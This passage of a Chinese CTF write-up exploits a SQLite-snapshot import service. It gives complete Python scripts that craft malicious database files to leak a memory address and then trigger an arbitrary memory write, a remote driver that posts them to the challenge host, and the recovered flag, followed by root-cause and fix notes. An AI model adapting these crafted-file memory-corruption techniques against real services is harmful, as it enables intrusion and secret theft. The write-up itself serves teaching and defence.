`0xffff0010 > nPage`，所以初始的 `SELECT substr(body,1,4092)` 读到 page 3 后会尝试把它当作下一页并触发 `SQLITE_CORRUPT`。这条 `sqlite3_exec` 的返回值被忽略，因此不影响后续 INSERT。hook 触发后，page 3 前两字节被清零，变成：

```text
00 00 00 10  == 16 == N1
```

从而引导预览 SELECT 继续读取 page 16。

- page 16：

```text
BE32(0..3)  = 32 (M1)
BE32(4..7)  = 0x964c72db = hash8(H, N1)
```

- page 32：

```text
BE32(0..3)  = 58 (N3)
BE32(4..7)  = 0xa64c8c0b = hash8(H, M1)
```

- page 58：

```text
BE32(0..3)  = 77 (N4)
BE32(4..7)  = 0xb04c9bc9 = hash8(H, N3)
BE16(8..9)  = 0x0048   (len = 0x48，触发额外 8 字节泄露)
```

#### 执行流程

1. 初始 `SELECT substr(body,1,4092) FROM notes WHERE id=1`：读取 page 1（slot 0）、page 2（slot 1）、page 3（slot 2）；SQLite 看到 page 3 的 next=`0xffff0010 > nPage`，返回 CORRUPT；返回值被忽略。
2. `INSERT INTO notes(title,body) VALUES('repair-marker','repair-marker')`：page 2 只有 15 字节空闲，放不下新 cell；`pPage->nOverflow = 1`，`pPage->nCell` 仍为 3；`balance()` 调用 `balance_deeper(page 2, ...)`；custom hook 检查 `pRoot->aData + 0x1000`（也就是 slot 2 的 page 3 数据），条件全部满足，清零 page 3 前两字节，`state = 1`。
3. 预览 `SELECT id,title,body FROM notes WHERE id=1`：row1 的 overflow 链现在为 `page 3 -> page 16 -> page 32 -> page 58`；读 page 16：state 1 -> 2；读 page 32：state 2 -> 3；读 page 58：state 3 -> 4，`len=0x48` 从 `0x1e28e0` 多复制 8 字节，`page58[0xc0:0xc8] = address_of(0x1e3e60)` 的大端字节；row1 payload 恰好结束于 page 58，不会继续读取 page 77；输出 `PREVIEW`。
4. 此时进程状态保持 `state = 4`。

#### 泄露偏移计算

- stageA row1 record header 长度 6，title `A` 占 1 字节；
- `nLocal = 1900`；
- 本地 body 字节数：`1900 - 7 = 1893`；
- page 3、16、32 各贡献 `usableSize-4 = 4084` 字节 body；
- 泄露位置在 page 58 的 offset `0xc0`，映射到 body 偏移：

```text
1893 + 3*4084 + (0xc0 - 4)
= 1893 + 12252 + 188
= 14333
```

所以：

```python
leak = body[14333:14341]
R0 = int.from_bytes(leak, 'big')
base = R0 - 0x1e3e60
```

### Step 10: Stage B 快照与重封装 flag

#### 页面结构

同一个 H 参数（`sv=1, uv=6, appid=16`），因此 state4 目标页仍是：

```text
N4 = 77
M4 = 512
hash8(H, 77) = 0xc14cb68c
```

Stage B 的 row1：

```text
title       = 'B'
body_len    = 10161
payload_len = 10168
nLocal      = 2000
overflow    = 2 页: page 77 -> page 512
cell_size   = 2 + 1 + 2000 + 4 = 2007
```

payload 长度计算：

- `serial_body = 12 + 2 * 10161 = 20334`（3 字节 varint）
- `header = 6` 字节
- `payload_len = 6 + 1 + 10161 = 10168`
- `nLocal = 2000`
- 剩余 `8168 = 2 * 4084`

#### page 77

page 77 同时承担“state4 校验页”和“overflow page”两个角色：

```text
bytes 0..3   = BE32(512)          == M4
bytes 4..7   = BE32(0xc14cb68c)   == hash8(H, N4)
bytes 8..15  = BE64(L)            # 任意写目标
bytes 16..47 = 32 字节写入内容    # 这里填全 0
```

其中：

```python
L = R0 + 0x1000   # 0x1e3e60 -> 0x1e4e60，即随机数缓冲区
```

#### page 512

在 state5 下，`xRead` 会直接返回 `0x1e3e60` 的合成页，不再读取磁盘上的 page 512。磁盘上的内容可放 fallback marker（例如 `DISK512FALL`），用于判断状态是否真的为 state4：

- 如果进程状态丢失（state=0），SQLite 会正常读取磁盘 page 512，body 中会出现 marker；
- 如果状态为 state4，则进入 state5，body 中出现 sealed flag record。

#### 执行流程

1. `REPAIR_COMMIT` 在同一个进程中检查 `state == 4`，通过。
2. schema 校验 `0x12650` 读取 page 1，不触碰目标页。
3. preview `SELECT id,title,body FROM notes WHERE id=1`：
   - 读取 row1，overflow 链指向 page 77；
   - `xRead` 读取 page 77：检查 `BE32(page[0:4]) == 512` 与 `BE32(page[4:8]) == hash8(H, 77)`；读取 `L = R0 + 0x1000`；把 32 个 0 写到 `0x1e4e60`，覆盖掉原来的 32 字节随机数；调用 `0x14610`：用固定 key `K` 解开真实 flag，因为 `A=B=C=D=0` 且 `R0/H` 已知，新 `derived_key` 和 `seal_id` 完全可预测，把 flag 重新 seal 到 `0x1e3e64`，设置 `[0x1e3a30] = M4 = 512`，`state = 5`；
   - SQLite 继续读取 page 77 的 next 指针 = 512，于是读取 page 512；
   - state5 `xRead` 返回合成页 `0x1e3e60`；
   - SQLite 把合成页当作 overflow page 处理，跳过前 4 字节 next 指针，从 `0x1e3e64` 开始复制 payload。
4. 返回 preview body，其中包含 sealed flag record。

#### 泄露偏移计算

- record header 6 字节，title `B` 占 1 字节；
- `nLocal = 2000`；
- 本地 body 字节数：`2000 - 7 = 1993`；
- page 77 贡献 `4084` 字节；
- page 512（合成页）贡献的 payload 从 body 偏移：

```text
1993 + 4084 = 6077
```

开始，正好是 `0x1e3e64` 的 sealed record 起始处。

### Step 11: 远程利用参数与结果

#### Stage A inspect

上传 `stageA.db`（文件名后缀必须是 `.nvdb`）：

```http
POST /api/v1/workspace/import
Content-Type: multipart/form-data

snapshot=@stageA.db;filename=snapA.nvdb
repair=1
```

远程返回（节选）：

```json
{
  "ok": true,
  "phase": "inspect",
  "preview": {
    "body_b64": "...",
    "id": 1,
    "title": "A",
    "type": "PREVIEW"
  },
  "repaired": true,
  "session": "kKxCjuw6-PJ8sdli6aCgnO1E0lQEn3Vs"
}
```

解码 preview body，取 `body[14333:14341]`：

```text
00 00 7f 08 51 f6 6e 60
```

按大端解释：

```text
R0   = 0x7f0851f66e60
base = R0 - 0x1e3e60 = 0x7f0851d83000
L    = R0 + 0x1000   = 0x7f0851f67e60
```

#### Stage B complete

用上面的 `L` 和全 0 的 32 字节写入构造 `stageB_remote.db`（512 页，2MB），使用同一个 session 提交：

```http
POST /api/v1/workspace/import/complete
Content-Type: multipart/form-data

snapshot=@stageB_remote.db;filename=snapB.nvdb
session=kKxCjuw6-PJ8sdli6aCgnO1E0lQEn3Vs
```

返回 `ok: true`，preview body 长度为 10161，偏移 6077 处出现：

```text
6890b65aacb86132 00000026 4f03f01b 6b0f91ac12905f31df7407bf5508634e99207b1859a1c3fad13b60cf7ddcff6c967016861d27
```

解析：

```text
seal_id = 0x6890b65aacb86132
len     = 0x26 = 38
fnv     = 0x4f03f01b
ct      = 6b0f91ac...861d27
```

由 `R0=0x7f0851f66e60`、`H=0x0907da00`、`A=B=C=D=0` 计算：

```text
derived_key = 8cf60c272767592eb62e3dd2623a35cf
seal_id     = 0x6890b65aacb86132
```

流密码解密 + FNV 校验通过，得到：

```text
flag{U5E3BGGHcN1qpjjsjt7fEQQVgSnAIk0o}
```

### Step 12: 完整复现代码

运行环境需要先下载并解压 `noted`、生成 `r8.db` 模板，再用同一 session 依次调用 inspect 和 complete。

#### 生成 reserve=8 的模板库

```python
import struct

PAGE = 4096

page = bytearray(PAGE)
page[0:16] = b"SQLite format 3\x00"
page[16:18] = struct.pack(">H", 4096)
page[18] = 1          # write version
page[19] = 1          # read version
page[20] = 8          # reserved space per page
page[21] = 64         # max embedded payload fraction
page[22] = 32
page[23] = 32

struct.pack_into(">I", page, 24, 1)       # change counter
struct.pack_into(">I", page, 28, 1)       # db size in pages
struct.pack_into(">I", page, 40, 0)       # schema cookie
struct.pack_into(">I", page, 44, 4)       # schema format
struct.pack_into(">I", page, 52, 0)       # auto-vacuum OFF（关键）
struct.pack_into(">I", page, 56, 1)       # UTF-8
struct.pack_into(">I", page, 60, 0)       # user_version
struct.pack_into(">I", page, 68, 0)       # application_id
struct.pack_into(">I", page, 92, 1)       # version-valid-for
struct.pack_into(">I", page, 96, 3037002) # sqlite version

h = 100
page[h] = 0x0d
page[h+1:h+3] = struct.pack(">H", 0)      # first freeblock
page[h+3:h+5] = struct.pack(">H", 0)      # nCell
page[h+5:h+7] = struct.pack(">H", 4088)   # cell content start
page[h+7] = 0

open("empty_r8.db", "wb").write(page)
```

然后：

```bash
cp empty_r8.db r8.db
./noted --init r8.db
```

此时 `r8.db` 中：

```text
notes        rootpage = 2
notes_fts_data    = 3
notes_fts_idx     = 4
notes_fts_content = 5
notes_fts_docsize = 6
notes_fts_config  = 7
```

#### `build_stageA.py`

```python
import struct
from pathlib import Path

PAGE = 4096
RESERVE = 8
USABLE = PAGE - RESERVE          # 4088
MAXLEAF = USABLE - 35            # 4053
MINLEAF = (USABLE - 12) * 32 // 255 - 23   # 488
OVFL = USABLE - 4                # 4084


def enc_varint(v):
    if v < 0x80:
        return bytes([v])
    if v < (1 << 14):
        return bytes([0x80 | (v >> 7), v & 0x7f])
    if v < (1 << 21):
        return bytes([0x80 | (v >> 14),
                      0x80 | ((v >> 7) & 0x7f),
                      v & 0x7f])
    if v < (1 << 28):
        return bytes([0x80 | (v >> 21),
                      0x80 | ((v >> 14) & 0x7f),
                      0x80 | ((v >> 7) & 0x7f),
                      v & 0x7f])
    raise ValueError("too big")


def fnv32(data):
    h = 0x811c9dc5
    for c in data:
        h = ((h ^ c) * 0x1000193) & 0xffffffff
    return h


def record_for(rowid, title: bytes, body_len: int):
    # id 是 INTEGER PRIMARY KEY，record 中存 NULL (serial type 0)
    serial_body = 12 + 2 * body_len
    hdr_vals = (
        enc_varint(0)
        + enc_varint(13 + 2 * len(title))
        + enc_varint(serial_body)
    )
    hdr_size = 1 + len(hdr_vals)
    while len(enc_varint(hdr_size)) + len(hdr_vals) != hdr_size:
        hdr_size = len(enc_varint(hdr_size)) + len(hdr_vals)
    header = enc_varint(hdr_size) + hdr_vals
    payload = header + title + b"\x00" * body_len
    return payload, len(header) + len(title) + body_len


def nlocal_for(payload_len):
    if payload_len <= MAXLEAF:
        return payload_len
    surplus = MINLEAF + (payload_len - MINLEAF) % OVFL
    return surplus if surplus <= MAXLEAF else MINLEAF


def build_cell(rowid, title: bytes, body_len: int, ovfl_pgno=None):
    payload, plen = record_for(rowid, title, body_len)
    nl = nlocal_for(plen)
    cell = enc_varint(plen) + enc_varint(rowid) + payload[:nl]
    if plen > nl:
        assert ovfl_pgno is not None
        cell += struct.pack(">I", ovfl_pgno)
    return cell, plen, nl


def build_stageA(outpath="stageA.db"):
    # row1: payload_len=18236, nLocal=1900, 4 个 overflow 页
    cell1, plen1, nl1 = build_cell(1, b"A", 18229, ovfl_pgno=3)
    assert (plen1, nl1, len(cell1)) == (18236, 1900, 1908)

    # row2 / row3: 填充 page2，使 nFree <= 0x1c
    cell2, plen2, nl2 = build_cell(2, b"B", 1060)
    cell3, plen3, nl3 = build_cell(3, b"C", 1073)
    assert len(cell2) == 1069 and len(cell3) == 1082

    sumcells = len(cell1) + len(cell2) + len(cell3)
    assert USABLE - 8 - 2 * 3 - sumcells == 15  # nFree

    cstart = USABLE - sumcells
    page2 = bytearray(PAGE)
    page2[0] = 0x0d
    struct.pack_into(">H", page2, 3, 3)          # nCell = 3
    struct.pack_into(">H", page2, 5, cstart)     # cell content start

    off3 = cstart
    off2 = off3 + len(cell3)
    off1 = off2 + len(cell2)
    page2[off3:off3 + len(cell3)] = cell3
    page2[off2:off2 + len(cell2)] = cell2
    page2[off1:off1 + len(cell1)] = cell1

    struct.pack_into(">H", page2, 8, off1)       # rowid 1
    struct.pack_into(">H", page2, 10, off2)      # rowid 2
    struct.pack_into(">H", page2, 12, off3)      # rowid 3

    sv, uv, app = 1, 6, 16
    H = fnv32(struct.pack(">III", sv, uv, app))
    N1 = (H & 0xf) + 0x10
    M1 = ((H >> 4) & 0xf) + 0x20
    N3 = ((H >> 8) & 0xf) + 0x30
    N4 = ((H >> 12) & 0xf) + 0x40
    M4 = 0x200 + (H & 0x1ff)

    hN1 = fnv32(struct.pack(">II", H, N1))
    hM1 = fnv32(struct.pack(">II", H, M1))
    hN3 = fnv32(struct.pack(">II", H, N3))

    tmpl = Path("r8.db").read_bytes()
    npages = 80
    out = bytearray(npages * PAGE)
    out[0:PAGE] = tmpl[0:PAGE]
    out[PAGE:2 * PAGE] = page2
    for p in (4, 5, 6, 7):
        out[(p - 1) * PAGE:p * PAGE] = tmpl[(p - 1) * PAGE:p * PAGE]

    def set_page(pgno, data):
        out[(pgno - 1) * PAGE:(pgno - 1) * PAGE + len(data)] = data

    # page3: 初始 next 指针为 0xffff00..|N1，hook 会清零高两字节变成 N1
    pg3 = bytearray(PAGE)
    struct.pack_into(">I", pg3, 0, 0xffff0000 | N1)
    set_page(3, pg3)

    # page16: M1 + hash(H, N1)
    pg16 = bytearray(PAGE)
    struct.pack_into(">II", pg16, 0, M1, hN1)
    set_page(16, pg16)

    # page32: N3 + hash(H, M1)
    pg32 = bytearray(PAGE)
    struct.pack_into(">II", pg32, 0, N3, hM1)
    set_page(32, pg32)

    # page58: N4 + hash(H, N3)，len=0x48 触发 8 字节泄露
    pg58 = bytearray(PAGE)
    struct.pack_into(">IIH", pg58, 0, N4, hN3, 0x48)
    set_page(58, pg58)

    # patch DB header
    struct.pack_into(">I", out, 28, npages)   # db size
    struct.pack_into(">I", out, 40, sv)       # schema_version
    struct.pack_into(">I", out, 60, uv)       # user_version
    struct.pack_into(">I", out, 68, app)      # application_id

    Path(outpath).write_bytes(out)
    print(f"[+] wrote {outpath}, H={H:#x}, N1={N1}, M1={M1}, "
          f"N3={N3}, N4={N4}, M4={M4}")


if __name__ == "__main__":
    build_stageA()
```

#### `build_stageB.py`

```python
import struct
import sys
from pathlib import Path

PAGE = 4096
RESERVE = 8
USABLE = PAGE - RESERVE
MAXLEAF = USABLE - 35
MINLEAF = (USABLE - 12) * 32 // 255 - 23
OVFL = USABLE - 4


def enc_varint(v):
    if v < 0x80:
        return bytes([v])
    if v < (1 << 14):
        return bytes([0x80 | (v >> 7), v & 0x7f])
    if v < (1 << 21):
        return bytes([0x80 | (v >> 14),
                      0x80 | ((v >> 7) & 0x7f),
                      v & 0x7f])
    raise ValueError


def fnv32(data):
    h = 0x811c9dc5
    for c in data:
        h = ((h ^ c) * 0x1000193) & 0xffffffff
    return h


def record_for(rowid, title: bytes, body_len: int):
    serial_body = 12 + 2 * body_len
    hdr_vals = (
        enc_varint(0)
        + enc_varint(13 + 2 * len(title))
        + enc_varint(serial_body)
    )
    hdr_size = 1 + len(hdr_vals)
    while len(enc_varint(hdr_size)) + len(hdr_vals) != hdr_size:
        hdr_size = len(enc_varint(hdr_size)) + len(hdr_vals)
    header = enc_varint(hdr_size) + hdr_vals
    payload = header + title + b"\x00" * body_len
    return payload, len(header) + len(title) + body_len


def nlocal_for(payload_len):
    if payload_len <= MAXLEAF:
        return payload_len
    surplus = MINLEAF + (payload_len - MINLEAF) % OVFL
    return surplus if surplus <= MAXLEAF else MINLEAF


def build_stageB(outpath, L, write32: bytes, npages=512):
    assert len(write32) == 32

    sv, uv, app = 1, 6, 16
    H = fnv32(struct.pack(">III", sv, uv, app))
    N1 = (H & 0xf) + 0x10
    M1 = ((H >> 4) & 0xf) + 0x20
    N3 = ((H >> 8) & 0xf) + 0x30
    N4 = ((H >> 12) & 0xf) + 0x40
    M4 = 0x200 + (H & 0x1ff)

    hN4 = fnv32(struct.pack(">II", H, N4))

    # row1: payload_len=10168, nLocal=2000, 2 个 overflow 页 77 -> 512
    body_len = 10161
    payload, plen = record_for(1, b"B", body_len)
    nl = nlocal_for(plen)
    assert plen == 10168 and nl == 2000 and plen - nl == 2 * OVFL

    cell = (
        enc_varint(plen)
        + enc_varint(1)
        + payload[:nl]
        + struct.pack(">I", 77)
    )
    cstart = USABLE - len(cell)

    page2 = bytearray(PAGE)
    page2[0] = 0x0d
    struct.pack_into(">H", page2, 3, 1)
    struct.pack_into(">H", page2, 5, cstart)
    struct.pack_into(">H", page2, 8, cstart)
    page2[cstart:cstart + len(cell)] = cell

    tmpl = Path("r8.db").read_bytes()
    out = bytearray(npages * PAGE)
    out[:PAGE] = tmpl[:PAGE]
    out[PAGE:2 * PAGE] = page2
    for p in (3, 4, 5, 6, 7):
        out[(p - 1) * PAGE:p * PAGE] = tmpl[(p - 1) * PAGE:p * PAGE]

    # page77: state4 校验页
    pg77 = bytearray(PAGE)
    struct.pack_into(">IIQ", pg77, 0, M4, hN4, L)
    pg77[0x10:0x30] = write32
    out[76 * PAGE:77 * PAGE] = pg77

    # page512: 磁盘 fallback marker（正常 state5 不会读磁盘）
    pg512 = bytearray(PAGE)
    struct.pack_into(">I", pg512, 0, 0)
    marker = b"DISK512FALL"
    pg512[4:4 + len(marker)] = marker
    out[511 * PAGE:512 * PAGE] = pg512

    struct.pack_into(">I", out, 28, npages)
    struct.pack_into(">I", out, 40, sv)
    struct.pack_into(">I", out, 60, uv)
    struct.pack_into(">I", out, 68, app)

    Path(outpath).write_bytes(out)
    return {
        "H": H, "N1": N1, "M1": M1,
        "N3": N3, "N4": N4, "M4": M4,
        "hN4": hN4,
    }


if __name__ == "__main__":
    L = int(sys.argv[1], 0)
    print(build_stageB(sys.argv[2], L, b"\x00" * 32, npages=512))
```

#### 加密/解密辅助函数

```python
import struct

MASK64 = (1 << 64) - 1


def rol64(x, n):
    return ((x << n) | (x >> (64 - n))) & MASK64


def ror64(x, n):
    return ((x >> n) | (x << (64 - n))) & MASK64


def rol32(x, n):
    return ((x << n) | (x >> (32 - n))) & 0xffffffff


def ror32(x, n):
    return ((x >> n) | (x << (32 - n))) & 0xffffffff


def fnv32(data):
    h = 0x811c9dc5
    for c in data:
        h = ((h ^ c) * 0x1000193) & 0xffffffff
    return h


def hash64(key, x):
    rcx = int.from_bytes(key[0:8], "big")
    rdx = int.from_bytes(key[8:16], "big")
    rsi = 0x4e5641554c545631
    arr = []

    for _ in range(28):
        rdi = (rsi << 13) & MASK64
        rsi ^= rdi
        rdi = rsi >> 7
        rdi ^= rsi
        rsi = (rdi << 17) & MASK64
        rsi ^= rdi

        rdi = (rcx + rdx + rsi) & MASK64
        rcx >>= 23
        rdi = rol64(rdi, 9)
        rcx ^= rdi
        rdx ^= rcx
        rdi = rcx >> 32
        rdx = rol64(rdx, 17)
        rdx = (rdx + 0x6d5a56e1) & MASK64
        arr.append((rdi ^ rcx ^ rdx) & 0xffffffff)

    eax = x & 0xffffffff
    esi = (x >> 32) & 0xffffffff
    for i in range(28):
        edx = arr[i]
        ecx = (eax >> 13) & 0xffffffff
        edx ^= eax
        ecx ^= esi
        edx = (edx * 0x6d5a56e1) & 0xffffffff
        esi_tmp = rol32(edx, 7)
        edx = (edx + 0x27d4eb2f) & 0xffffffff
        edx = ror32(edx, 11)
        ecx ^= esi_tmp
        esi = eax
        edx ^= ecx
        eax = (edx ^ 0xa5c39e71) & 0xffffffff

    return ((eax << 32) | (esi & 0xffffffff)) & MASK64


FIXED_KEY = bytes.fromhex("945594db8fa772cece87badde97b5738")
MAGIC1 = 0x4e5646534e415032
MAGIC2 = 0xa5c39e71d36b4c21
MAGIC3 = 0x6e76666461746132


def derive_reseal_key(R0, H, A=0, B=0, C=0, D=0):
    mid = (H ^ (H << 32) ^ MAGIC1) & MASK64
    k1 = hash64(FIXED_KEY, (rol64(R0, 17) ^ mid ^ A ^ D) & MASK64)
    k2 = hash64(FIXED_KEY, (mid ^ C ^ ror64(R0, 23) ^ B ^ MAGIC2) & MASK64)
    derived_key = k1.to_bytes(8, "big") + k2.to_bytes(8, "big")
    seal_id = (
        rol64(R0, 13) ^ (H << 32) ^ A ^ B ^ C ^ D ^ MAGIC3
    ) & MASK64
    return derived_key, seal_id


def decrypt_stream(key, id_value, ciphertext):
    out = bytearray()
    for i, c in enumerate(ciphertext):
        ks = hash64(key, (i // 8) ^ id_value).to_bytes(8, "big")
        out.append(c ^ ks[i % 8])
    return bytes(out)
```

#### 远程利用驱动

> 需先载入上节“加密/解密辅助函数”中的 `fnv32`、`derive_reseal_key`、`decrypt_stream`（或与驱动脚本放在同一文件中运行）。

```python
import base64
import json
import requests

BASE = "http://web-b40f456e5b.ccb.xctf.org.cn"
S = requests.Session()

# ---------- Stage A: inspect ----------
with open("stageA.db", "rb") as f:
    r = S.post(
        BASE + "/api/v1/workspace/import",
        files={"snapshot": ("snapA.nvdb", f, "application/octet-stream")},
        data={"repair": "1"},
    )
j = r.json()
print("inspect:", j.get("ok"), j.get("phase"), j.get("session"))

sess = j["session"]
bodyA = base64.b64decode(j["preview"]["body_b64"])
R0 = int.from_bytes(bodyA[14333:14341], "big")
base = R0 - 0x1e3e60
L = R0 + 0x1000
print(f"R0={R0:#x} base={base:#x} L={L:#x}")

# ---------- Stage B: build completion snapshot ----------
import importlib.util
spec = importlib.util.spec_from_file_location("build_stageB", "build_stageB.py")
bs = importlib.util.module_from_spec(spec)
spec.loader.exec_module(bs)
info = bs.build_stageB("stageB_remote.db", L, b"\x00" * 32, npages=512)
print("stageB info:", info)

# ---------- Stage B: complete ----------
with open("stageB_remote.db", "rb") as f:
    r2 = S.post(
        BASE + "/api/v1/workspace/import/complete",
        files={"snapshot": ("snapB.nvdb", f, "application/octet-stream")},
        data={"session": sess},
    )
j2 = r2.json()
print("complete:", j2.get("ok"), j2.get("phase"))

bodyB = base64.b64decode(j2["preview"]["body_b64"])
assert b"DISK512FALL" not in bodyB, "state 未持久化或未触发 state4"

# 偏移 6077 开始是合成页中的 sealed flag record
rec = bodyB[6077:]
seal_id = int.from_bytes(rec[0:8], "big")
flag_len = int.from_bytes(rec[8:12], "big")
flag_fnv = int.from_bytes(rec[12:16], "big")
ct = rec[16:16 + flag_len]

derived_key, calc_id = derive_reseal_key(R0, info["H"], A=0, B=0, C=0, D=0)
assert calc_id == seal_id
plain = decrypt_stream(derived_key, seal_id, ct)
assert fnv32(plain) == flag_fnv
print("flag:", plain.decode())
```

#### Execution Result

关键输出（节选）：

```text
inspect: True inspect kKxCjuw6-PJ8sdli6aCgnO1E0lQEn3Vs
R0=0x7f0851f66e60 base=0x7f0851d83000 L=0x7f0851f67e60
complete: True complete
flag: flag{U5E3BGGHcN1qpjjsjt7fEQQVgSnAIk0o}
```

---

## Reflection

本题的切入点不是常规 SQLite 解析漏洞，而是把 SQLite 的 PageCache、VFS 与业务层“快照兼容性修复”状态机结合起来：只有理解 `xFetch` 的槽位顺序、`balance_deeper` 的触发时机、`xRead` 的状态迁移与全局变量布局，才能用纯手写的 `.nvdb` 快照把状态机推到 state 5。

### 踩坑与调试记录

1. **上传文件名必须以 `.nvdb` 结尾**：同样内容用 `test.db` 上传会返回 `snapshot validation failed`，改用 `filename=snapA.nvdb` 后成功。
2. **reserve=8 必须在建库时就设置**：先用 reserve=0 创建 schema 再改 header 第 20 字节为 8，会导致 SQLite 3.37.2 报 `database disk image is malformed`，因为原有 cell 数据可能位于 page 的最后 8 字节中。
3. **offset 52 的 auto-vacuum 字段必须为 0**：如果该字段非 0，page 2 会变成 pointer-map 页，notes 表 rootpage 会变成 3，`pRoot->pgno == 2` 的 hook 就无法触发。
4. **初始 SELECT 返回 CORRUPT 是正常的**：`REPAIR_PREVIEW` 不检查 `SELECT substr(body,1,4092)` 的返回值；page 3 初始 next 指针 `0xffff0010` 故意超出 `nPage`，让首次 SELECT 提前失败即可，随后 INSERT 触发 hook，把 page 3 前两字节清零，next 指针变成 `N1`。
5. **要让 page 2 的 slot 紧邻 page 3 的 slot**：自定义 PageCache 的 16 个页缓冲区是连续分配的；schema 校验阶段先读 page 1（slot 0）和 page 2（slot 1），随后 SELECT row1 读取 overflow page 3（slot 2），`balance_deeper` 在 INSERT 时触发，此时 `page2->aData + 0x1000 == page3->pBuf`。
6. **`0x1e2920` 的泄露依赖 `len=0x48`**：只复制 64 字节（`len <= 0x40`）时不会泄露；`len` 上限 `0x48`，而 scratch 只从页里填了 `0x40` 字节，多出来的 8 字节正好是 `0x1e2920` 保存的指向 `0x1e3e60` 的大端地址。
7. **泄露值是大端字节序列**：直接按小端读取会得到一个非规范值，必须使用：

   ```python
   R0 = int.from_bytes(body[14333:14341], 'big')
   ```

8. **写入地址是 `R0 + 0x1000`**：`R0 = address_of(0x1e3e60)`，`0x1e4e60 - 0x1e3e60 = 0x1000`，这样正好覆盖 32 字节的 `getrandom` 随机缓冲区。
9. **complete 阶段必须复用同一 session/进程**：inspect 阶段把状态推进到 4 后，complete 阶段不会重新计算 H；如果状态丢失，`REPAIR_COMMIT` 会走 state=0 分支，不会触发 `0x14610`。可以通过 page 512 的 `DISK512FALL` marker 判断是否真正进入了 state5。
10. **大文件上传时的 `100 Continue`**：Stage B 约 2MB，curl 可能先收到 `HTTP/1.1 100 Continue`；如果保存了完整响应头，解析 JSON 时应从 `{"ok"` 开始找，或者用 `requests` 直接 `r.json()`。

### 根因与修复建议

**根因**

1. **不可信快照页提供绝对地址，被直接用于内存写**：state4 解析页内 8 字节作为目标地址 `L`，直接把 32 字节复制到 `L`，没有白名单/边界/基址校验。
2. **scratch 缓冲区复制长度不一致**：填 `0x40` 字节，却允许复制 `0x48` 字节，越界部分恰好是保存自身指针的全局变量，导致 PIE 基址泄露。
3. **状态机把可用于解密的随机材料放在可被任意写覆盖的全局区**：覆盖 `0x1e4e60` 后，重封装 flag 使用的 key/nonce 可被攻击者完全预测。
4. **状态跨两次请求持久化**：inspect 留下的 `state=4` 可在 complete 阶段继续推进，且 H/目标页号不会重新计算。

**修复方向**

- 禁止从快照数据中取绝对地址做写操作；改为页号/偏移等受限值。
- 严格校验复制长度不超过实际填充长度。
- 将用于重新封装 secret 的随机材料保存在不可被快照页影响的内存，或每次重新生成。
- 每次 complete 重新校验快照与状态的一致性，而非跨请求保留全局状态机。
